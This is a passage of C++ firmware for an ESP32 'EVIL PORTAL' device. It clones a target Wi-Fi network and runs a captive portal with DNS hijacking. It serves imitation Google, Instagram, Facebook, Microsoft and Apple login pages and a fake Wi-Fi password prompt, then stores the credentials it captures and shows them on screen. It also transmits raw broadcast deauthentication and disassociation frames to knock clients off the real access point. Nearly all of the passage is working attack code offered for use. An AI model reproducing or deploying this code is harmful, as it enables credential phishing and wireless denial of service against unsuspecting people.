  auto markVisitorDone = [&](uint32_t key) {
    for (int i = 0; i < visitorCount; i++)
      if (visitors[i].ip == key) { visitors[i].done = true; return; }
  };

  auto noCache = [&]() {
    server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    server.sendHeader("Pragma", "no-cache");
    server.sendHeader("Connection", "close");
  };
  auto sendDone = [&]() {
    noCache();
    server.send(200, "text/html",
                "<HTML><HEAD><TITLE>Success</TITLE></HEAD>"
                "<BODY>Success</BODY></HTML>");
  };

  String escSsid = htmlEscape(shownSsid);

  bool arabicSsid = false;
  for (size_t i = 0; i < apSsid.length(); i++) {
    if ((uint8_t)apSsid[i] > 0x7E) {
      arabicSsid = true;
      break;
    }
  }

  auto sendWifi = [&](bool bad) {
    String page = FPSTR(WIFI_PASS_HTML);
    page.replace("%SSID%", escSsid);
    page.replace("%ARSTYLE%", arabicSsid ? "block" : "none");
    page.replace("%ARABIC%",
                 arabicSsid ? "أدخل كلمة مرور شبكة الواي فاي للمتابعة"
                            : "");
    page.replace("%ERRMSG%", bad ? "Incorrect Wi-Fi password. Use 8-63 printable characters and try again." : "");
    page.replace("%IP%", WiFi.softAPIP().toString());
    noCache();
    server.send(200, "text/html", page);
  };

  auto sendCaptured = [&]() {
    const char *doneHtml = (mode == 2) ? CAPTURE_HTML : FIRMWARE_DONE_HTML;
    String page = FPSTR(doneHtml);
    page.replace("%SSID%", escSsid);
    page.replace("%IP%", WiFi.softAPIP().toString());
    noCache();
    server.send(200, "text/html", page);
  };

  auto sendSocial = [&](bool bad) {
    String page;
    const char *errMsg = "Invalid email address or password.";
    switch (prov) {
      case 0:
        page = FPSTR(GOOGLE_HTML);
        errMsg = "Wrong password. Try again or click Forgot password to reset it.";
        break;
      case 1:
        page = FPSTR(INSTAGRAM_HTML);
        errMsg = "Sorry, your password was incorrect. Please double-check your password.";
        break;
      case 2:
        page = FPSTR(FACEBOOK_HTML);
        errMsg = "The password you've entered is incorrect.";
        break;
      case 3:
        page = FPSTR(MICROSOFT_HTML);
        errMsg = "Your account or password is incorrect.";
        break;
      case 4:
        page = FPSTR(APPLE_HTML);
        errMsg = "Your Apple Account or password is incorrect.";
        break;
      default:
        page = FPSTR(EMAIL_HTML);
        break;
    }
    page.replace("%SSID%", escSsid);
    page.replace("%ERRSTYLE%", bad ? "block" : "none");
    page.replace("%ERRMSG%", bad ? errMsg : "");
    noCache();
    server.send(200, "text/html", page);
  };

  // NVS commits are deferred out of the HTTP handler: the response goes out
  // first, then the loop flushes this pending copy after ~30 ms of radio calm.
  // Bounded FIFO so a failed NVS write retries instead of dropping the key.
  static const int kPendMax = 8;
  static String pendS[kPendMax], pendP[kPendMax];
  static int pendHead = 0, pendCount = 0;
  static uint32_t pendAt = 0;
  auto flushPendingCred = [&](bool force) {
    if (!pendCount) return;
    if (!force && (int32_t)(millis() - pendAt) < 0) return;
    while (pendCount) {
      int i = pendHead;
      if (!saveCred(pendS[i], pendP[i])) {
        pendAt = millis() + 1000;   // keep pending; retry once per second
        Serial.println("[PORTAL] NVS save failed - keeping pending");
        return;
      }
#ifdef CYD_DEBUG
      Serial.printf("[PORTAL] %s | %s\n", pendS[i].c_str(), pendP[i].c_str());
#endif
      pendS[i] = "";
      pendP[i] = "";
      pendHead = (pendHead + 1) % kPendMax;
      pendCount--;
    }
    pendAt = 0;
  };
  auto queueCred = [&](const String &s, const String &p) {
    if (pendCount >= kPendMax) {   // queue full: keep the newest capture
      pendS[pendHead] = "";
      pendP[pendHead] = "";
      pendHead = (pendHead + 1) % kPendMax;
      pendCount--;
    }
    int i = (pendHead + pendCount) % kPendMax;
    pendS[i] = s;
    pendP[i] = p;
    pendCount++;
    if (!pendAt) pendAt = millis() + 30;
  };
  auto passValid = [](const String &p) -> bool {
    if (p.length() < 8 || p.length() > 63) return false;
    for (size_t i = 0; i < p.length(); i++) {
      uint8_t c = (uint8_t)p[i];
      if (c < 0x20 || c > 0x7E) return false;
    }
    return true;
  };
  auto recordWifi = [&](const String &passIn) {
    String pass = passIn;
    if (pass.length() > 64) pass = pass.substring(0, utf8Trim(pass.c_str(), 64));
    if (pass.length() == 0) pass = "(blank)";
    lastPass = pass;
    hits++;
    noteCred(shownSsid, pass);
    markVisitorDone((uint32_t)server.client().remoteIP());
    sendCaptured();            // reply first: no NVS/radio stall before send
    queueCred(shownSsid, pass);
  };
  auto recordSocial = [&](const String &emailIn, const String &passIn) {
    String email = emailIn;
    if (email.length() > 64) email = email.substring(0, utf8Trim(email.c_str(), 64));
    String pass = passIn;
    if (pass.length() > 64) pass = pass.substring(0, utf8Trim(pass.c_str(), 64));
    if (email.length() == 0) email = "(blank)";
    if (pass.length() == 0) pass = "(blank)";
    String capture = email + " / " + pass;
    lastPass = capture;
    hits++;
    String label = String(provName) + ":" + shownSsid;
    noteCred(label, capture);
    markVisitorDone((uint32_t)server.client().remoteIP());
    sendCaptured();            // reply first, persist after the loop resumes
    queueCred(label, capture);
  };

  if (mode == 2) {
    server.on("/", HTTP_GET, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      sendSocial(false);
    });
    server.on("/social", HTTP_POST, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      String email = server.arg("email");
      String pass = server.arg("pass");
      if (email.length() == 0 && pass.length() == 0) {
        sendSocial(true);
        return;
      }
      recordSocial(email, pass);
    });
  } else {
    server.on("/", HTTP_GET, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      sendWifi(false);
    });
    server.on("/login", HTTP_POST, [&]() {
      noteVisitor();
      if (visitorDone((uint32_t)server.client().remoteIP())) { sendDone(); return; }
      String pass = server.arg("pass");
      if (!passValid(pass)) {
        Serial.printf("[PORTAL] login rejected: len=%u (want 8-63 printable)\n",
                      (unsigned)pass.length());
        sendWifi(true);        // error page only: no hits/done/NVS burned
        return;
      }
      recordWifi(pass);
    });
  }

  server.on("/login", HTTP_GET, [&]() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
  });
  server.on("/social", HTTP_GET, [&]() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
  });

  static const char *captive[] = {
      "/generate_204", "/gen_204", "/generate204",
      "/captiveportal/generate_204", "/mobile/status.php",
      "/check_network_status.txt", "/connectivity-check",
      "/connectivity-check.html", "/hotspot-detect.html",
      "/library/test/success.html", "/success.txt", "/ncsi.txt",
      "/connecttest.txt", "/redirect", "/canonical.html", "/portal",
      "/wpad.dat", "/favicon.ico"};
  auto redirectPortal = [&]() {
    // Post-capture unknown probes answer 204 so the OS stops reopening the
    // sheet; before capture keep the iOS/portal redirect.
    if (visitorDone((uint32_t)server.client().remoteIP())) {
      noCache();
      server.send(204, "text/plain", "");
      return;
    }
    server.sendHeader("Location", "http://192.168.4.1/", true);
    server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    server.sendHeader("Pragma", "no-cache");
    server.send(302, "text/html", "<html><body>redirect</body></html>");
  };
  // Android's probe is happiest when the probe URL answers 200 with the
  // actual login page: it renders that body inside the "Sign in to network"
  // sheet immediately. A bare 302 makes some builds decide the network has
  // no internet and skip the sheet entirely, which is exactly the "internet
  // may not be available" + nothing happens behaviour.
  auto captiveServe = [&]() {
    // noteVisitor is done once by the caller (captivePost) to avoid double REQ.
    String path = server.uri();
    // Per-visitor done flag: a phone that already submitted gets OS success
    // on every probe so it stops re-opening the sheet, while another phone
    // that just joined still gets the login page and its own captive sheet.
    if (visitorDone((uint32_t)server.client().remoteIP())) {
      if (path == "/generate_204" || path == "/gen_204" ||
          path == "/captiveportal/generate_204") {
        noCache();
        server.send(204, "text/plain", "");
        return;
      }
      if (path == "/hotspot-detect.html" ||
          path == "/library/test/success.html" ||
          path == "/canonical.html") {
        noCache();
        server.send(200, "text/html",
                    "<HTML><HEAD><TITLE>Success</TITLE></HEAD>"
                    "<BODY>Success</BODY></HTML>");
        return;
      }
      if (path == "/ncsi.txt") {
        noCache();
        server.send(200, "text/plain", "Microsoft NCSI");
        return;
      }
      if (path == "/connecttest.txt") {
        noCache();
        server.send(200, "text/plain", "Microsoft Connect Test");
        return;
      }
      if (path == "/success.txt") {
        noCache();
        server.send(200, "text/plain", "success");
        return;
      }
      // Already captured: every other probe gets a clean 204 so the OS marks
      // the network connected instead of re-opening the sheet.
      noCache();
      server.send(204, "text/plain", "");
      return;
    }
    if (path == "/favicon.ico" || path == "/wpad.dat") {
      noCache();
      server.send(404, "text/plain", "");
      return;
    }
    if (mode == 2) sendSocial(false);
    else sendWifi(false);
  };
  // A captive sheet posts back to the probe host it is showing, so every
  // captive path accepts the form too instead of only re-rendering the page.
  auto captivePost = [&]() {
    noteVisitor();
    uint32_t key = (uint32_t)server.client().remoteIP();
    String pass = server.arg("pass");
    if (pass.length() == 0) pass = server.arg("password");
    if (pass.length() == 0) pass = server.arg("p");
    String email = server.arg("email");
    if (mode == 2 && (email.length() || pass.length())) {
      if (visitorDone(key)) { sendDone(); return; }
      recordSocial(email, pass);
      return;
    }
    if (pass.length()) {
      if (visitorDone(key)) { sendDone(); return; }
      if (!passValid(pass)) {
        Serial.printf("[PORTAL] captive login rejected: len=%u\n",
                      (unsigned)pass.length());
        sendWifi(true);
        return;
      }
      recordWifi(pass);
      return;
    }
    captiveServe();
  };
  for (size_t i = 0; i < sizeof(captive) / sizeof(captive[0]); i++) {
    server.on(captive[i], HTTP_ANY, captivePost);
  }

  server.onNotFound(redirectPortal);

  dns.setTTL(60);
  dns.setErrorReplyCode(DNSReplyCode::NoError);
  bool dnsOk = dns.start(53, "*", WiFi.softAPIP());
  Serial.printf("[PORTAL] dns start ok=%d ip=%s\n", dnsOk ? 1 : 0,
                WiFi.softAPIP().toString().c_str());
  if (!dnsOk) Serial.println("[PORTAL] DNS bind failed, retrying in loop");
  uint32_t lastDnsRetry = millis();
  server.begin();
  Serial.println("[PORTAL] http server begin port=80");

  // DHCP option 6 goes last: DNS is bound and HTTP is listening before any
  // client can receive a lease pointing at the portal resolver.
  {
    esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (apNetif) {
      esp_netif_ip_info_t ipInfo;
      if (esp_netif_get_ip_info(apNetif, &ipInfo) == ESP_OK) {
        esp_netif_dns_info_t portalDns = {};
        portalDns.ip.type = ESP_IPADDR_TYPE_V4;
        portalDns.ip.u_addr.ip4 = ipInfo.ip;
        setPortalDns(apNetif, portalDns, 1, &origPortalDns, &origPortalDnsEn);
        origPortalDnsSaved = true;
      }
    }
  }

  if (doDeauth) {
    // Learn the real AP's clients on the channel the softAP is already using.
    // No hopping: the AP owns the radio, the sniffer just listens alongside it.
    memcpy(gOwnApMac, apMacNow, 6);
    startClientSniff(true, target.bssid, channel);
    setProbeLearning(false);   // only genuinely associated clients get kicked
  }
  // Driver softAP beacons (pinned to 100 TU above) are the only clone beacon
  // source: hand-built raw beacons duplicated the BSSID with a mismatched TSF
  // and only ran while unjoined, so they were dropped.

  uint16_t seq = 0;
  uint32_t lastUni = 0;
  uint32_t lastBcast = 0;
  uint32_t deauthFrames = 0;
  uint32_t lastDeauthLog = 0;
  uint32_t lastStaPoll = 0;
  uint32_t lastChCheck = 0;
  uint32_t pauseUntil = millis() + 250;    // brief boot calm only; never renewed
  int joined = 0;
  int zeroPolls = 0;
  uint32_t lastZero = 0;
  bool kickQuiet = false;
  int lastHits = 0;
  bool chDriftLogged = false;
  uint32_t lastDraw = 0;
  const char *modeName =
      mode == 0 ? "CAPTIVE CLONE" : (mode == 1 ? "DEAUTH CLONE" : "NEW SSID");

  // Clone clients are sacred. Keep this list live and pruned straight from
  // the softAP station table; if a client drops out, allow an instant
  // broadcast retry instead of waiting out the old cadence gap.
  auto refreshJoined = [&]() -> bool {
    wifi_sta_list_t stas;
    memset(&stas, 0, sizeof(stas));
    if (esp_wifi_ap_get_sta_list(&stas) != ESP_OK) return false;
    int prev = joined;
    joined = stas.num;
    cacheJoined(stas);
    if (prev > 0 && joined == 0) lastBcast = 0;
    return true;
  };

  // Right rail: captures + device visits merged newest-first, 5 rows visible,
  // scrolls by tapping the rail when the feed holds more than 5 entries.
  const int kRailRows = 5;
  const int kRailTop = 62;
  const int kRailNewTop = 102;   // feed starts below the NEW PASS card
  const int kRailRowH = 28;
  int railFirst = 0;
  int railTotal = 0;
  struct RailRow {
    uint8_t kind;   // 0 capture, 1 visitor
    uint32_t at;
    int idx;
  };
  auto buildRail = [&](RailRow *out, int maxN) -> int {
    static RailRow tmp[18];   // single-threaded: save loop stack
    int n = 0;
    for (int i = 0; i < gRailCount && n < 18; i++) {
      if (i == 0) continue;   // newest capture has its own card on top
      tmp[n].kind = 0; tmp[n].at = gRailAt[i]; tmp[n].idx = i; n++;
    }
    for (int i = 0; i < visitorCount && n < 18; i++) {
      tmp[n].kind = 1; tmp[n].at = visitors[i].last; tmp[n].idx = i; n++;
    }
    for (int i = 1; i < n; i++) {   // insertion sort, newest first
      RailRow k = tmp[i];
      int j = i - 1;
      while (j >= 0 && (int32_t)(tmp[j].at - k.at) < 0) {
        tmp[j + 1] = tmp[j];
        j--;
      }
      tmp[j + 1] = k;
    }
    if (n > maxN) n = maxN;
    memcpy(out, tmp, sizeof(RailRow) * n);
    return n;
  };

  bool stop = false;
  bool bootLowSeen = false;
  uint32_t bootLowAt = 0;

  // On-screen STOP: visible header button + whole header band tap (covers
  // the back X). Tap must be a fresh down edge in the zone, held >=20 ms and
  // released inside the zone; a stray pre-existing latch cannot fire it.
  // BOOT still exits on a continuous 1.5 s hold.
  const int stopBtnX = W - 56, stopBtnY = 4, stopBtnW = 52, stopBtnH = 24;
  auto paintStopBtn = [&](uint16_t bg, const char *lbl) {
    t.fillRoundRect(stopBtnX, stopBtnY, stopBtnW, stopBtnH, 5, bg);
    t.drawRoundRect(stopBtnX, stopBtnY, stopBtnW, stopBtnH, 5, C_TEXT);
    t.setTextDatum(MC_DATUM);
    t.setTextColor(C_BG, bg);
    t.drawString(lbl, stopBtnX + stopBtnW / 2, stopBtnY + stopBtnH / 2, 2);
    t.setTextDatum(TL_DATUM);
  };
  auto inStopZone = [&](int x, int y) -> bool {
    return y < HEADER_H + 8 ||
           (x >= stopBtnX && x < stopBtnX + stopBtnW &&
            y >= stopBtnY && y < stopBtnY + stopBtnH);
  };
  int stopPhase = 0;   // 0 idle, 1 down in zone, 2 down canceled
  bool stopEligible = false;
  bool railHeld = false;
  uint32_t stopDownAt = 0;
  int stopDownX = 0, stopDownY = 0;
  const char *kStopHint = "X/STOP TAP=STOP  BOOT HOLD=STOP";

  auto serviceInput = [&]() {
    if (stop) return;
    if (ui.screensaverActive()) return;
    if (digitalRead(0) == LOW) {
      if (!bootLowSeen) {
        bootLowSeen = true;
        bootLowAt = millis();
      } else if ((uint32_t)(millis() - bootLowAt) >= 1500) {
        Serial.println("[PORTAL] exit boot-hold");
        Serial.println("[PORTAL] exit reason=boot-hold");
        paintStopBtn(C_GOOD, "STOP");
        ui.footer("STOPPED - RESTORING RADIO");
        stop = true;
        return;
      }
    } else {
      bootLowSeen = false;
    }

    int sx = 0, sy = 0;
    bool down = ui.touch().read(sx, sy);
    if (down) {
      if (!railHeld) {
        railHeld = true;
        if (stopPhase == 0 && !inStopZone(sx, sy) && sx >= 172) {
          bool hasNew = gRailCount > 0;
          int railRows = hasNew ? kRailRows - 1 : kRailRows;
          int railTop = hasNew ? kRailNewTop : kRailTop;
          if (railTotal > railRows) {
            if (sy < railTop + (railRows * kRailRowH) / 2) {
              if (railFirst > 0) railFirst--;
            } else if (railFirst + railRows < railTotal) {
              railFirst++;
            }
            lastDraw = 0;   // force redraw with the new scroll offset
          }
        }
      }
      if (stopPhase == 0) {
        if (inStopZone(sx, sy)) {
          stopPhase = 1;
          stopDownAt = millis();
          stopEligible = false;
          stopDownX = sx;
          stopDownY = sy;
          paintStopBtn(C_AMBER, "STOP");
        }
      } else if (stopPhase == 1) {
        int dx = sx - stopDownX, dy = sy - stopDownY;
        if (!inStopZone(sx, sy) || dx > 36 || dx < -36 || dy > 36 ||
            dy < -36) {
          stopPhase = 2;
          paintStopBtn(C_BAD, "STOP");
        } else if ((uint32_t)(millis() - stopDownAt) >= 20) {
          stopEligible = true;
        }
      }
    } else {
      railHeld = false;
      if (stopPhase == 1 && stopEligible) {
        Serial.println("[PORTAL] exit header-tap");
        Serial.println("[PORTAL] exit reason=header-tap");
        paintStopBtn(C_GOOD, "STOP");
        ui.footer("STOPPED - RESTORING RADIO");
        stop = true;
      } else if (stopPhase != 0) {
        paintStopBtn(C_BAD, "STOP");
      }
      stopPhase = 0;
      stopEligible = false;
    }
  };
  std::function<void()> servicePortal = serviceInput;

  portENTER_CRITICAL(&gSniffMux);
  for (int i = 0; i < 8; i++) gRecentJoinUntil[i] = 0;
  portEXIT_CRITICAL(&gSniffMux);
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  paintStopBtn(C_BAD, "STOP");
  ui.footer(kStopHint);
  while (!stop) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      ui.header("EVIL PORTAL", true);
      paintStopBtn(C_BAD, "STOP");
      ui.footer(kStopHint);
      lastDraw = 0;
      stopPhase = 0;
      stopEligible = false;
      ui.touch().clearLatch();
      continue;
    }
    serviceInput();
    if (stop) break;

    if (dnsOk) {
      dns.processNextRequest();
    } else if (millis() - lastDnsRetry >= 500) {
      lastDnsRetry = millis();
      dnsOk = dns.start(53, "*", WiFi.softAPIP());
      if (dnsOk) Serial.println("[PORTAL] DNS bind recovered");
    }
    server.handleClient();
    serviceInput();
    if (stop) break;
    flushPendingCred(false);

    // Poll the softAP station table unconditionally (every 20 ms, all modes)
    // so JOINED is real before every kick decision.
    if (millis() - lastStaPoll >= 20) {
      lastStaPoll = millis();
      refreshJoined();
      if (doDeauth) {
        if (joined > 0) {
          zeroPolls = 0;
        } else if (millis() - lastZero >= 400) {
          lastZero = millis();
          if (zeroPolls < 4) zeroPolls++;
        }
        gAssocPending.store(false, std::memory_order_release);   // informational latch only; never pauses kicks
        kickQuiet = ((int32_t)(millis() - pauseUntil) < 0);
      }
    }

    // Keep the softAP pinned to the target channel in case the driver drifts
    // (skip while joined/guarded/recent: set_channel would disrupt the guest).
    if (joined == 0 && !anyRecentJoined() && !anyGuardActive() &&
        millis() - lastChCheck >= 500) {
      lastChCheck = millis();
      uint8_t p = 0;
      wifi_second_chan_t s = WIFI_SECOND_CHAN_NONE;
      if (esp_wifi_get_channel(&p, &s) == ESP_OK && p != channel) {
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (!chDriftLogged) {
          chDriftLogged = true;
          Serial.printf("[PORTAL] channel drift %u != %u, re-pinned\n", p, channel);
        }
      }
    }

    // Clone clients are sacred: never unicast them, never broadcast while
    // any is associated. Broadcast paths skip any guarded STA too.
    if (doDeauth) {
      kickQuiet = ((int32_t)(millis() - pauseUntil) < 0);
      if (!kickQuiet) {
        uint32_t now = millis();
        if (joined == 0) {
          uint32_t gap = (mode == 1) ? 120 : 180;
          if ((uint32_t)(now - lastBcast) >= gap) {
            lastBcast = now;
            // Re-check the STA list immediately before EVERY broadcast burst.
            if (refreshJoined() && joined == 0) {
              int skipped = 0;
              int kicked = kickLearned(seq, target.bssid, 3, &skipped, nullptr,
                                       &stop, &dns, &server, &servicePortal);
              if (stop) break;
              deauthFrames += (uint32_t)kicked * kDeauthFramesPerBurst;
              // kickLearned takes time; re-check STA list again before the
              // broadcast burst so a fresh clone client is never hit.
              if (refreshJoined() && joined == 0 && !anyGuardActive() &&
                  !anyRecentJoined()) {
                uint8_t bcast[26] = {0xC0, 0x00, 0x3a, 0x01,
                                     0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
                memcpy(bcast + 10, target.bssid, 6);
                memcpy(bcast + 16, target.bssid, 6);
                bcast[24] = 0x07;
                int bn = mode == 1 ? 4 : 2;
                for (int i = 0; i < bn; i++) {
                  // Re-poll before EVERY raw frame; abort the rest of the
                  // burst the instant a clone client associates.
                  if (!refreshJoined() || joined > 0 || anyGuardActive() ||
                      anyRecentJoined()) break;
                  serviceInput();
                  if (stop) break;
                  uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
                  bcast[22] = (uint8_t)(sc & 0xFF);
                  bcast[23] = (uint8_t)(sc >> 8);
                  rawTx(bcast, sizeof(bcast));
                  deauthFrames++;
                  bcast[0] = 0xA0;   // disassoc, same addresses
                  bcast[24] = 8;     // disassoc reason 8 (leaving BSS)
                  if (!refreshJoined() || joined > 0 || anyGuardActive() ||
                      anyRecentJoined()) break;
                  serviceInput();
                  if (stop) break;
                  sc = (uint16_t)((seq++ & 0x0FFF) << 4);
                  bcast[22] = (uint8_t)(sc & 0xFF);
                  bcast[23] = (uint8_t)(sc >> 8);
                  rawTx(bcast, sizeof(bcast));
                  deauthFrames++;
                  bcast[0] = 0xC0;
                  bcast[24] = 0x07;
                  // Keep DNS/HTTP/input responsive during the burst.
                  if (dnsOk) dns.processNextRequest();
                  server.handleClient();
                  serviceInput();
                  if (stop) break;
                }
                if (stop) break;
              }
            }
            // A phone may have finished joining mid-burst: refresh at once so
            // the very next burst cannot touch it.
            refreshJoined();
          }
        } else if ((uint32_t)(now - lastUni) >= 240) {
          lastUni = now;
          refreshJoined();
          if (joined > 0) {
            int kicked = kickLearned(seq, target.bssid, 2, nullptr, nullptr,
                                     &stop, &dns, &server, &servicePortal);
            deauthFrames += (uint32_t)kicked * kDeauthFramesPerBurst;
            if (stop) break;
          }
          refreshJoined();
        }
      }
      if (millis() - lastDeauthLog >= 2000) {
        lastDeauthLog = millis();
        Serial.printf("[PORTAL] kick sent=%lu joined=%d quiet=%d txOk=%lu txFail=%lu\n",
                      (unsigned long)deauthFrames, joined, kickQuiet ? 1 : 0,
                      (unsigned long)gTxOk, (unsigned long)gTxFail);
      }
    }

    if (!asleep && !ui.screensaverActive() &&
        (hits != lastHits || lastDraw == 0 || millis() - lastDraw > 1200)) {
      if (hits != lastHits) railFirst = 0;   // new capture: top of feed
      lastHits = hits;
      lastDraw = millis();

      t.fillRect(0, HEADER_H, W, H - HEADER_H - FOOTER_H, C_BG);
      t.setTextDatum(TL_DATUM);

      // Left column: target, mode, kick state.
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("SSID", 12, 38, 1);
      t.setTextColor(C_TEXT, C_BG);
      char sbuf[40];
      ui.textFit(shownSsid.c_str(), sbuf, sizeof(sbuf), 150, 2);
      t.drawString(sbuf, 12, 48, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MODE", 12, 70, 1);
      t.setTextColor(C_GREEN, C_BG);
      ui.textFit(modeName, sbuf, sizeof(sbuf), 156, 2);
      t.drawString(sbuf, 12, 80, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString(doDeauth ? "KICK" : "PROVIDER", 12, 102, 1);
      t.setTextColor(doDeauth && kickQuiet ? C_AMBER : C_GREEN, C_BG);
      const char *stateTxt = doDeauth ? (kickQuiet ? "QUIET" : "KICKING")
                                      : (mode == 2 ? provName : "clone only");
      ui.textFit(stateTxt, sbuf, sizeof(sbuf), 150, 2);
      t.drawString(sbuf, 12, 112, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("JOINED", 12, 136, 1);
      t.setTextColor(C_TEXT, C_BG);
      char jb[8];
      snprintf(jb, sizeof(jb), "%d", doDeauth ? joined : 0);
      t.drawString(jb, 12, 146, 3);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("REQ", 62, 136, 1);
      t.setTextColor(reqs ? C_GREEN : C_MUTED, C_BG);
      char rb[8];
      snprintf(rb, sizeof(rb), "%u", (unsigned)reqs);
      t.drawString(rb, 62, 146, 3);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString(apPass.length() ? "WPA2" : "OPEN", 118, 136, 1);
      t.setTextColor(apPass.length() ? C_GREEN : C_AMBER, C_BG);
      t.drawString("AP", 118, 146, 3);

      if (hiddenTarget) {
        t.setTextColor(C_AMBER, C_BG);
        t.drawString("HIDDEN", 12, 162, 1);
      }
      if (bssidFail) {
        char wb[32];
        snprintf(wb, sizeof(wb), "CLONE FAILED - MAC");
        t.setTextColor(C_BAD, C_BG);
        t.drawString(wb, 12, 172, 1);
      } else if (cloneBssid) {
        char mb[24];
        snprintf(mb, sizeof(mb), "CLONE %02X:%02X:%02X", apMacNow[3], apMacNow[4], apMacNow[5]);
        t.setTextColor(C_AMBER, C_BG);
        t.drawString(mb, 12, 172, 1);
        snprintf(mb, sizeof(mb), "TGT   %02X:%02X:%02X", target.bssid[3], target.bssid[4], target.bssid[5]);
        t.setTextColor(C_MUTED, C_BG);
        t.drawString(mb, 12, 182, 1);
      }

      // ---- Right rail: NEW PASS card + scrollable merged feed ----
      t.drawFastVLine(170, 36, H - 36 - FOOTER_H - 4, C_GREEN_DIM);
      RailRow rows[18];
      railTotal = buildRail(rows, 18);
      bool hasNew = gRailCount > 0;
      int railRows = hasNew ? kRailRows - 1 : kRailRows;
      int railTop = hasNew ? kRailNewTop : kRailTop;
      if (railFirst > railTotal - railRows) railFirst = railTotal - railRows;
      if (railFirst < 0) railFirst = 0;
      t.setTextColor(C_MUTED, C_BG);
      snprintf(sbuf, sizeof(sbuf), "CAP %d  VIS %d", hits, visitorCount);
      t.drawString(sbuf, 176, 38, 1);
      if (railTotal > railRows) {
        t.setTextColor(C_AMBER, C_BG);
        char pg[14];
        int lastRow = min(railFirst + railRows, railTotal);
        snprintf(pg, sizeof(pg), "%d-%d/%d", railFirst + 1, lastRow, railTotal);
        t.setTextDatum(TR_DATUM);
        t.drawString(pg, W - 6, 38, 1);
        t.setTextDatum(TL_DATUM);
      }
      if (hasNew) {
        // Newest captured secret, pinned above the feed so scrolling never
        // hides it.
        char nm[96], l1[48], l2[48];
        const int cardX = 172, cardY = 46, cardW = W - 174, cardH = 54;
        const int passW = W - 182;
        t.fillRect(cardX, cardY, cardW, cardH, C_PANEL2);
        t.drawRect(cardX, cardY, cardW, cardH, C_AMBER);
        t.setTextColor(C_AMBER, C_PANEL2);
        t.drawString("NEW PASS", 176, 48, 1);
        ui.textFit(gRailSsid[0].c_str(), l1, sizeof(l1), 134, 1);
        t.setTextColor(C_MUTED, C_PANEL2);
        t.drawString(l1, 176, 56, 1);
        snprintf(nm, sizeof(nm), "%s", gRailPass[0].c_str());
        int plen = (int)strlen(nm);
        l1[0] = 0;
        l2[0] = 0;
        int ci = 0;
        for (; ci < plen && ci < 21; ci++) {
          l1[ci] = nm[ci];
          l1[ci + 1] = 0;
          if (t.textWidth(l1, 2) > passW) { l1[ci] = 0; break; }
        }
        if (ci < plen) {
          int cj = 0;
          for (; ci + cj < plen && cj < 20; cj++) {
            l2[cj] = nm[ci + cj];
            l2[cj + 1] = 0;
            if (t.textWidth(l2, 2) > passW) { l2[cj] = 0; break; }
          }
          if (ci + cj < plen) {   // overflow: fit ".." in the remaining width
            while (cj > 0) {
              l2[cj] = '.';
              l2[cj + 1] = '.';
              l2[cj + 2] = 0;
              if (t.textWidth(l2, 2) <= passW) break;
              cj--;
            }
            if (cj == 0) { l2[0] = '.'; l2[1] = '.'; l2[2] = 0; }
          }
        }
        t.setTextColor(C_GOOD, C_PANEL2);
        t.drawString(l1, 176, 65, 2);
        if (l2[0]) t.drawString(l2, 176, 82, 2);
      }
      static const char *osName[] = {"?", "ANDROID", "IOS", "WINDOWS",
                                     "MAC", "LINUX"};
      int rowW = hasNew ? 130 : 134;
      for (int i = 0; i < railRows && railFirst + i < railTotal; i++) {
        const RailRow &rr = rows[railFirst + i];
        int ry = railTop + i * kRailRowH;
        uint16_t bg = (i & 1) ? C_PANEL : C_BG;
        t.fillRect(172, ry, W - 172, kRailRowH - 1, bg);
        char b1[44], b2[44];
        if (rr.kind == 0) {
          ui.textFit(gRailSsid[rr.idx].c_str(), b1, sizeof(b1), rowW, 1);
          ui.textFit(gRailPass[rr.idx].c_str(), b2, sizeof(b2), rowW, 1);
          t.setTextColor(C_TEXT, bg);
          t.drawString(b1, 176, ry + 3, 1);
          t.setTextColor(C_AMBER, bg);
          t.drawString(b2, 176, ry + 14, 1);
        } else {
          const auto &v = visitors[rr.idx];
          uint8_t *o = (uint8_t *)&v.ip;
          uint8_t os = v.os < 6 ? v.os : 0;
          snprintf(b1, sizeof(b1), "%u.%u.%u.%u %s", o[0], o[1], o[2], o[3],
                   osName[os]);
          ui.textFit(b1, b2, sizeof(b2), rowW, 1);
          t.setTextColor(C_GREEN, bg);
          t.drawString(b2, 176, ry + 3, 1);
          bool live = (millis() - v.last) < 12000;
          const char *st = v.done ? "done" : (live ? "joined" : "seen");
          snprintf(b1, sizeof(b1), "%s  %lus ago", st,
                   (unsigned long)((millis() - v.last) / 1000));
          t.setTextColor(v.done ? C_GOOD : (live ? C_AMBER : C_MUTED), bg);
          t.drawString(b1, 176, ry + 14, 1);
        }
      }
      if (railTotal == 0 && !hasNew) {
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("waiting for a device...", 176, 68, 1);
      }
      if (railTotal > railRows) {
        t.setTextColor(C_AMBER, C_BG);
        int ax = W - 8;
        if (railFirst > 0) t.drawString("^", ax, railTop + 2, 1);
        if (railFirst + railRows < railTotal)
          t.drawString("v", ax, railTop + (railRows - 1) * kRailRowH + 19, 1);
      }

      ui.footer(railTotal > railRows
                    ? "RAIL SCROLL  X/STOP TAP=STOP"
                    : kStopHint);
    }

    delay(2);
  }

  flushPendingCred(true);   // persist any reply already sent before teardown
  ui.waitRelease(400);
  setProbeLearning(true);
  if (doDeauth) stopClientSniff();
